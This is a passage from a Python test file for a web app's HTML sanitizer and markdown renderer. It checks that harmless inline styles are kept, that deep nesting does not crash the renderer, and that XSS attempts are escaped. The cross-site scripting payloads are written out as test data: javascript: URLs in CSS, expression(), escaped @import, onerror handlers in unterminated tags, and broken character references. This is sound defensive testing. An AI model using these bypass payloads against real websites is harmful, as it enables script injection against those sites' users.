        "<span style=\"@import 'http://example.com/x.css'\">x</span>",
        r'<span style="\40 import \27 http://example.com/x.css\27 ">x</span>',
        # on a tag whose style comes from the generic '*' attributes
        '<td style="background:url(javascript:alert(1))">x</td>',
    ]
    for vector in vectors:
        # the whole element is escaped, so it renders as inert text
        assert clean_html(vector) == str(escape(vector)), vector


def test_clean_html_style_harmless():
    """Ordinary inline styles must keep working."""
    for harmless in [
        '<span style="color:red">x</span>',
        '<span style="opacity:0.8;text-align:justify">x</span>',
        '<td style="text-align:center">x</td>',
        '<span style="background:url(/attachments/img.png)">x</span>',
        '<span style="background:url(\'https://example.com/img.png\')">x</span>',
        '<span style="background:url(https://example.com/a.png?a=1&amp;b=2)">x</span>',
        '<span style="font-family:\'Java Script\'">x</span>',
        '<span style="content:\'a/*b\'">x</span>',
    ]:
        assert clean_html(harmless) == harmless, harmless


def test_markdown_style_dangerous():
    """The same, through the renderer."""
    for md in [
        '<span style="background:url(javascript:alert(1))">x</span>',
        '<span style="width:expression(alert(1))">x</span>',
        r'<span style="background:url(\6a avascript:alert(1))">x</span>',
    ]:
        html, _, _ = render.markdown(md)
        assert not _find_injections(html), (md, html)
        # no element is left at all, the source shows up as text
        assert BeautifulSoup(html, "html.parser").find("span") is None
    # a harmless style survives the round trip
    html, _, _ = render.markdown('<span style="color:red">x</span>')
    span = BeautifulSoup(html, "html.parser").find("span")
    assert span is not None
    assert span.attrs.get("style") == "color:red"


def test_pygments_render_lines():
    code = "# Head\n\n```python\ns = \"\"\"a\nb\"\"\"\n```\n<b>\n"
    lines = pygments_render_lines(code, "markdown")
    # one line of html per line of code, each with balanced spans
    assert len(lines) == len(code.splitlines())
    for line in lines:
        assert line.count("<span") == line.count("</span>")
    assert lines[0] == '<span class="gh"># Head</span>'
    assert "&lt;b&gt;" in lines[-1]
    # unknown languages are escaped
    assert pygments_render_lines("<i>\nx", "nonexistent") == ["&lt;i&gt;", "x"]


def test_markdown_unterminated_tag_no_xss():
    """
    A tag without its closing ">" at the end of a html block must not pass,
    the following paragraph would complete it in the browser.
    """
    for md in [
        "<div>\n<img src=x onerror=alert(1) \n\nfoo\n",
        "<div>\n<img src=x\nonerror=alert(1)\n\nfoo\n",
        '<div>\n<img alt="a>b" src=x onerror=alert(1) \n\nfoo\n',
        "<div>\n</img src=x onerror=alert(1) \n\nfoo\n",
        "<div>\n<!-- x\n\n--><img src=x onerror=alert(1)>\n",
        # inline html: mistune needs the closing ">", the tag stays text
        "random <div>\n<img src=x onerror=alert(1) \n\nfoo\n",
    ]:
        html, _, _ = render.markdown(md)
        assert not _find_injections(html), (md, html)
    # the dangling tag is escaped, the paragraph stays
    html, _, _ = render.markdown(
        "<div>\n<img src=x onerror=alert(1) \n\nfoo\n"
    )
    assert "&lt;img src=x onerror=alert(1)" in html
    assert "<p>foo</p>" in html
    # complete tags and text with a lone "<" are left alone
    html, _, _ = render.markdown("<div>\n1 < 2 <b>x</b>\n</div>\n")
    assert "<b>x</b>" in html


def test_clean_html_unterminated_tag():
    assert clean_html('<div>\n<img src=x onerror=alert(1) \n').startswith(
        "&lt;div&gt;"
    )
    assert clean_html('<div>\n<a\n').startswith("&lt;div&gt;")
    assert clean_html('<div>AT&T') == '<div>AT&T'
    assert clean_html('<div>a &amp') == '<div>a &amp'
    assert clean_html('<span>') == '<span>'


def test_markdown_charref_before_tag_no_xss():
    """
    A "&#" that is no character reference makes html.parser stop, the tags
    behind it must not pass unchecked, the browser parses them as tags.
    """
    for md in [
        '<div>\n&#\n<img src=x onerror="alert(1)">\n\nfoo;\n',
        '<div>\n&#\n<img src=x onerror="alert(1)" \n\nfoo;\n',
        '<div>&#<img src=x onerror="alert(1)"></div>\n\nfoo;\n',
        '<div>\n&#\n<img src=x onerror="alert(1)" \n;\n\nfoo;\n',
        '<div>\n&#x\n<img src=x onerror="alert(1)">\n\nfoo;\n',
        '<div>\n&# <img src=x onerror="alert(1)">\n\nfoo;\n',
    ]:
        html, _, _ = render.markdown(md)
        assert not _find_injections(html), (md, html)


def test_clean_html_charref_before_tag():
    for block in [
        '<div>\n&#\n<img src=x onerror="alert(1)">\n',
        '<div>\n&#\n<img src=x onerror="alert(1)" \n',
        '<div>&#<img src=x onerror="alert(1)"></div>',
        '<div>\n&#\n<img src=x onerror="alert(1)" \n;\n',
    ]:
        assert clean_html(block).startswith("&lt;div&gt;"), block
    # valid character references are left alone
    assert clean_html('<div>&#38; <b>x</b></div>') == (
        '<div>&#38; <b>x</b></div>'
    )
    assert clean_html('<div>&#x26; <b>x</b></div>') == (
        '<div>&#x26; <b>x</b></div>'
    )


@pytest.mark.parametrize(
    "md",
    [
        ":::a\n" * 400,
        ">!" * 400 + " x\n",
        ">|" * 400 + " x\n",
        "".join(">" * (i + 1) + " [!NOTE]\n" for i in range(400)),
        "{{Video " * 400 + "x" + "}}" * 400 + "\n",
        ":::a\n>!>|" * 400 + "\n",
    ],
    ids=["fancy", "spoiler", "fold", "alert", "embedding", "mixed"],
)
def test_nested_blocks_no_recursion_error(md):
    """Deeply nested blocks must not raise a RecursionError."""
    html, _, _ = render.markdown(md)
    assert html
